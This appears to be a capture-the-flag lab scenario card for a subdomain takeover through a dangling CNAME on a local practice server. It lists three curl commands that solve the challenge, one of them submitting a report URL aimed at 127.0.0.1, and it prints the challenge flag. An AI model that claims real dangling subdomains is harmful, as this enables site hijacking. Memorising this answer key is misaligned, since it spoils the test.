# Scenario 150 — Subdomain takeover via dangling CNAME

**Port:** 8150 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** SUB-TAKEOVER

```
curl -d 'host=dev.acme.lab' http://localhost:8150/provider/claim
curl -d url=http://127.0.0.1:80/dev http://localhost:8150/report
curl http://localhost:8150/flag-status
```

## Flag
`FLAG{c21b2b04aead9929e9b2737b4b092197}`
